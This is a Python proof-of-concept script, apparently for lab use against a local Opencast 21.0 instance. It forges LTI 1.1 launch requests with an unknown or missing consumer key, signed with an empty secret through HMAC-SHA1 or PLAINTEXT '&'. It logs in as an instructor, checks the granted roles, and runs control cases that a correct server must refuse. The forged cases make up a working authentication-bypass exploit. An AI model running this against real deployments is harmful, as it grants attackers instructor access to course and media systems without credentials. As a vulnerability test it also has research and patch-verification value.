#!/usr/bin/env python3
"""Opencast 21.0 LTI 1.1 launch with an unknown consumer key, signed with an empty secret.

Lab only: talks to http://127.0.0.1:8981. Standard library only.

Usage: python3 -I forge.py <case>
  forged        unknown consumer key, signed with the empty secret (HMAC key "&")
  forged-plain  unknown consumer key, oauth_signature_method=PLAINTEXT, oauth_signature="&"
  forged-nokey  oauth_consumer_key omitted entirely, signed with the empty secret
  ctl-guess     unknown consumer key, signed with the secret "guess"         -> must be refused
  ctl-wrong     the configured key "moodle-key", signed with the empty secret -> must be refused
  ctl-real      the configured key, signed with its real secret              -> must be accepted
Prints the launch response, then /info/me.json fetched with the session cookie it set.
"""
import base64, hashlib, hmac, http.cookiejar, json, secrets, sys, time
import urllib.parse, urllib.request

BASE = "http://127.0.0.1:8981"
LAUNCH = BASE + "/lti"
REAL_SECRET = "Lab-Secret-Known-Only-To-Moodle-7f3a"


def enc(s):
    return urllib.parse.quote(str(s), safe="~-._")


def sign(params, url, consumer_secret):
    items = sorted((enc(k), enc(v)) for k, v in params.items())
    norm = "&".join(f"{k}={v}" for k, v in items)
    base = "&".join(["POST", enc(url), enc(norm)])
    key = enc(consumer_secret) + "&"          # no token secret in a 2-legged LTI launch
    mac = hmac.new(key.encode(), base.encode(), hashlib.sha1).digest()
    return base64.b64encode(mac).decode(), key


def launch(case):
    key, secret = {
        "forged": ("attacker-unknown-key", ""),
        "forged-plain": ("attacker-unknown-key", ""),
        "forged-nokey": (None, ""),
        "ctl-guess": ("attacker-unknown-key", "guess"),
        "ctl-wrong": ("moodle-key", ""),
        "ctl-real": ("moodle-key", REAL_SECRET),
    }[case]
    p = {
        "lti_message_type": "basic-lti-launch-request",
        "lti_version": "LTI-1p0",
        "resource_link_id": "lab-link-1",
        "user_id": "victim-teacher",
        "roles": "Instructor",
        "context_id": "COURSE-PHYS101",
        "tool_consumer_instance_guid": "lab-guid",
        "oauth_signature_method": "HMAC-SHA1",
        "oauth_timestamp": str(int(time.time())),
        "oauth_nonce": secrets.token_hex(12),
        "oauth_version": "1.0",
    }
    if key is not None:
        p["oauth_consumer_key"] = key
    if case == "forged-plain":
        # PLAINTEXT: the signature is enc(consumer_secret) + "&" + enc(token_secret), i.e. just "&"
        p["oauth_signature_method"] = "PLAINTEXT"
        p["oauth_signature"], hkey = "&", "&"
    else:
        p["oauth_signature"], hkey = sign(p, LAUNCH, secret)

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(jar), NoRedirect())
    body = urllib.parse.urlencode(p).encode()
    req = urllib.request.Request(LAUNCH, data=body, method="POST",
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        r = opener.open(req, timeout=60)
        code, loc = r.status, r.headers.get("Location")
    except urllib.error.HTTPError as e:
        code, loc = e.code, e.headers.get("Location")
    cookies = [c.name for c in jar]
    print(f"[{case}] consumer_key={key!r} hmac_key={hkey!r}")
    print(f"[{case}] POST /lti -> HTTP {code} location={loc} cookies={cookies}")

    me = opener.open(urllib.request.Request(BASE + "/info/me.json"), timeout=60)
    d = json.load(me)
    user = d.get("user", {})
    roles = d.get("roles", [])
    print(f"[{case}] /info/me.json user={user.get('username')!r} provider={user.get('provider')!r}")
    print(f"[{case}] roles={sorted(roles)}")


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


if __name__ == "__main__":
    launch(sys.argv[1] if len(sys.argv) > 1 else "forged")
